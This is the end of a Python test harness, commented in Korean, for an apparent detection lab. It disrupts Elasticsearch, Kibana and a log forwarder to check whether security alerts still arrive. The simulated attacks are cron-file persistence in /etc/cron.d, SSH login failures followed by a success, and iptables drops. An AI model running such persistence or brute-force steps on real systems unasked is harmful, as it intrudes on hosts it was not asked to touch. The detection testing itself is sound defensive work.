    """멈춘 상태에서 공격하고, 되살린 뒤 알림이 오는지 본다. during 이면 멈춘 동안 이미 와 있어야 한다."""
    begin = time.time()
    stop()
    stopped = time.time()
    try:
        attack()
        time.sleep(hold)
    finally:
        healing = time.time()
        heal()
    healed = time.time()
    while time.time() - healed < wait and not [x for x in alerts_for(needle) if x["at"] > healed - 1]:
        if (repeats or during) and alerts_for(needle):
            break
        time.sleep(1)
    time.sleep(6)  # 한 번 더 오는지 본다
    got = alerts_for(needle)
    late = [x["at"] - healed for x in got if x["at"] > healed - 1]
    beats = [x for x in received(stopped) if x["type"] == "heartbeat" and x["at"] < healing]
    sick = [x for x in beats if not x["healthy"]]
    beat = f"이상 알림 ({sick[0]['at'] - begin:.0f}초 만에)" if sick else ("정상" if beats else "끊김")
    early, unique = len(got) - len(late), len({x["id"] for x in got})
    ok = unique == 1 and (bool(late) or repeats or (during and early > 0)) and (len(got) > 1 if repeats else len(got) == 1) and (bool(sick) or not expect_beat)
    print(f"{key} 끝", flush=True)
    return key, title, early, max(0, late[0]) if late else None, len(got), unique, beat, ok


def outage() -> int:
    mark = f"lab{uuid.uuid4().hex[:6]}"
    kibana, es = (run([*COMPOSE, "ps", "-q", x]) for x in ("kibana", "elasticsearch"))

    def writable(ok: bool) -> None:
        lab.api("PUT", f"{lab.ES}/lab-forwarder/_settings", {"index.blocks.write": not ok})

    def cron(key: str):
        return {"attack": lambda: root(f"echo '# lab' > /etc/cron.d/{mark}-{key}"), "needle": f"/etc/cron.d/{mark}-{key}"}

    try:
        rows = [
            broken("O1", "윗단이 꺼짐", lambda: run([*COMPOSE, "stop", "-t", "1", "upstream"]), lambda: run([*COMPOSE, "start", "upstream"]), 20, **cron("O1")),
            broken("O2", "윗단이 받고도 응답을 못 함", lambda: mode("drop"), lambda: mode("ok"), 22, repeats=True, **cron("O2")),
            broken("O3", "전달 프로그램이 죽음", lambda: run([*COMPOSE, "kill", "forwarder"]), lambda: run([*COMPOSE, "up", "-d", "forwarder"]), 15, **cron("O3")),
            broken("O4", "Kibana 가 멈춤 (룰이 돌지 않음)", lambda: run(["docker", "pause", kibana]), lambda: run(["docker", "unpause", kibana]), 45, expect_beat=True, **cron("O4")),
            # 디스크가 차면 Elasticsearch 가 쓰기를 막는다. 읽기는 되므로 생존 신호가 정상으로 보이면 안 된다
            broken("O7", "전달 위치를 저장하지 못함", lambda: writable(False), lambda: writable(True), 70, expect_beat=True, during=True, **cron("O7")),
            broken("O5", "Elasticsearch 가 멈춤", lambda: run(["docker", "pause", es]), lambda: run(["docker", "unpause", es]), 25, expect_beat=True, **cron("O5")),
        ]
    finally:
        root(f"rm -f /etc/cron.d/{mark}-*")
    return report(rows)


def cut() -> int:
    """실험 011 의 A7 과 같은 길이(2분 30초)로 수집을 끊는다. 그때 Grafana 알림은 끝내 오지 않았다."""
    mark = f"lab{uuid.uuid4().hex[:6]}"
    es_ip = ssh("awk '$2==\"elasticsearch\"{print $1}' /etc/hosts")
    rule = f"OUTPUT -d {es_ip} -j DROP"

    def attack() -> None:
        fail = " ".join(SSH) + f" -o BatchMode=yes {mark}@127.0.0.1 true"
        run([*VM_COMPOSE, "exec", "-T", "vm", "bash", "-c", "; ".join([fail] * 3)], check=False)  # 마지막 root() 접속이 "성공"이 된다
        root(f"echo '# lab' > /etc/cron.d/{mark}")

    try:
        row = broken("O6", "VM → Elasticsearch 가 2분 30초 끊김", lambda: root(f"iptables -I {rule}"), lambda: root(f"iptables -D {rule}"), 145,
                     attack=attack, needle=f"/etc/cron.d/{mark}", expect_beat=True, wait=180)
        start = time.time() - 400
        login = [x for x in received(start) if x["type"] == "alert" and x["rule_id"] == lab.CUSTOM["rule_id"]]
        print("같은 시간에 한 SSH 공격(3번 실패한 뒤 성공) 알림:", len(login), "건")
    finally:
        root(f"iptables -D {rule} 2>/dev/null; rm -f /etc/cron.d/{mark}")
    return report([row])


def normal() -> int:
    """평범한 관리 작업만 하고 울리는 룰을 센다. 차단하거나 사람을 부르면 실패다. 기록만 하는 것은 괜찮다."""
    start = time.time()
    root("""export DEBIAN_FRONTEND=noninteractive; apt-get update -qq; apt-get install -y -qq tree >/dev/null; useradd -m lab-dev; usermod -aG adm lab-dev
printf '[Service]\\nExecStart=/usr/bin/sleep 5\\n' > /etc/systemd/system/lab-app.service; systemctl daemon-reload; systemctl start lab-app
(crontab -l 2>/dev/null; echo '0 3 * * * /usr/bin/true') | crontab -; systemctl restart cron
sed -i 's/^#*Compress=.*/Compress=yes/' /etc/systemd/journald.conf; systemctl restart systemd-journald
tail -5 /var/log/syslog; ss -ltn; ps aux | head -3; df -h; cp /etc/hosts /tmp/hosts.bak; tar -czf /tmp/lab-logs.tgz -C /var/log dpkg.log
logrotate -f /etc/logrotate.d/rsyslog; curl -s -o /dev/null http://127.0.0.1:8480/hello
echo '{}' > /tmp/lab-body.json; curl -s -m 2 -d @/tmp/lab-body.json http://10.213.99.9:8080/api; wget -q -O /dev/null http://127.0.0.1:8480/hello
ssh -o BatchMode=yes -o ConnectTimeout=2 deploy@10.213.99.9 true; modprobe dummy; modprobe -r dummy
apt-get remove -y -qq tree >/dev/null; userdel -r lab-dev; rm -f /etc/systemd/system/lab-app.service /tmp/hosts.bak /tmp/lab-logs.tgz /tmp/lab-body.json; crontab -r; systemctl daemon-reload; true""")
    time.sleep(30)
    everything = [x for x in received() if x["type"] == "alert"]
    # 앞에서 한 공격을 기본 룰이 한 번 더 알릴 때가 있다 (id 만 다르고 재료는 같다. 실험 014). 관리 작업의 결과와 섞지 않는다
    before = {(x["rule_id"], x["source_ip"]) for x in everything if x["at"] < start and x["source_ip"]}
    got = [x for x in everything if x["at"] >= start]
    again = [x for x in got if (x["rule_id"], x["source_ip"]) in before]
    got = [x for x in got if x not in again]
    print(f"관리 작업 {time.time() - start - 30:.0f}초 동안 알림 {len(got)}건")
    for x in again:
        print(f"  (세지 않음) 앞에서 한 공격을 다시 알림: {rule_name(x['rule_id'])} {x['source_ip']}")
    for (rule, sev), n in Counter((x["rule_id"], x["severity"]) for x in got).most_common():
        print(f"  {n}건 {action_of(rule)} {sev} {rule_name(rule)}: {next(x['file'] or x['command'] or x['reason'] for x in got if x['rule_id'] == rule)}")
    return 1 if any(x["action"] != "log" for x in got) else 0


if __name__ == "__main__":
    sys.stdout.reconfigure(encoding="utf-8")
    actions = {"up": up, "check": check, "outage": outage, "cut": cut, "normal": normal}
    if len(sys.argv) != 2 or sys.argv[1] not in actions:
        raise SystemExit(__doc__)
    sys.exit(actions[sys.argv[1]]())
